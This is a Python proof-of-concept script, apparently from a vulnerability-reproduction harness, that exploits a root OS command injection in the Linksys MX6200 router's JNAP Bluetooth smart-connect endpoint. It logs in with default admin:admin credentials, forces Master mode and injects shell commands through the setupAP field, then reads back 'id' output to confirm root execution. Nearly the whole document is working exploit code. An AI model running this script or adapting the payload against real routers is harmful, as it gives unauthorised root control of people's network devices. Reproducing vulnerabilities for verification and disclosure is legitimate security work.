#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-bt-btsmc-setupap-rce - JNAP nodes/btsmartconnect/BTRequestStartSmartConnectClient
setupAP -> btsmartconnect.btRequestStartSmartConnectClient -> bluetooth.btStartSmartConnectClient2(setupAP)
-> btRunCentralCommand2('-S', setupAP) -> io.popen('/etc/init.d/run_central2.sh -S <setupAP> &')
-> root OS command injection (Linksys MX6200 1.0.14.216738).

Same preconditions as the pin variant (admin auth + Master mode).
"""
import argparse
import sys

from _common import Checks, finish, http_request, jnap, nonce, parse_target

ACTION = "nodes/btsmartconnect/BTRequestStartSmartConnectClient"
FIELD = "setupAP"
MARKER = "rv_bt_btsmc_setupap"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (80 port)")
    ap.add_argument("--https-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "http")
    https_port = args.https_port or (port + 1)
    n = nonce()
    payload = f"x & id > /www/ui/local/dynamic/{MARKER}; echo {n} >> /www/ui/local/dynamic/{MARKER}; #"
    print(f"target={args.target} host={host} http={port} https={https_port} nonce={n}")
    print(f"payload={payload!r}")

    checks = Checks()

    st, j, _ = jnap(host, port, ACTION, {FIELD: payload}, creds=None)
    checks.add("control: no credentials -> _ErrorUnauthorized",
               (j or {}).get("result") == "_ErrorUnauthorized",
               f"result={(j or {}).get('result')}")

    st, j, _ = jnap(host, port, "nodes/smartmode/GetDeviceMode", {})
    mode = ((j or {}).get("output") or {}).get("mode")
    if mode != "Master":
        _, j2, _ = jnap(host, port, "nodes/smartmode/SetDeviceMode",
                        {"mode": "Master"}, creds="admin:admin")
        r2 = (j2 or {}).get("result")
        _, j3, _ = jnap(host, port, "nodes/smartmode/GetDeviceMode", {})
        mode = ((j3 or {}).get("output") or {}).get("mode")
        checks.add("precondition: admin SetDeviceMode Master -> mode=Master",
                   r2 in ("OK", "ErrorAlreadyMaster") and mode == "Master",
                   f"set={r2} now={mode}")
    else:
        checks.add("precondition: device already in Master mode", True, f"mode={mode}")

    st, j, txt = jnap(host, port, ACTION, {FIELD: payload},
                      creds="admin:admin", timeout=40)
    checks.add("trigger: authenticated setupAP injection accepted -> OK",
               (j or {}).get("result") == "OK",
               f"HTTP {st} body={txt[:160]!r}")

    st, body = http_request(f"https://{host}:{https_port}/ui/local/dynamic/{MARKER}")
    fresh = ("uid=0" in body) and (not n or n in body)
    checks.add("readback: /ui/local/dynamic/%s contains root id output and nonce" % MARKER,
               st == 200 and fresh, f"HTTP {st} body[:120]={body[:120]!r}")

    if checks.all_ok:
        first = body.splitlines()[0] if body.splitlines() else body
        finish("PASS",
               f"JNAP {ACTION} {FIELD}=shell payload returned OK and executed `id` as root: "
               f"HTTPS GET /ui/local/dynamic/{MARKER} -> '{first[:60]}'")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
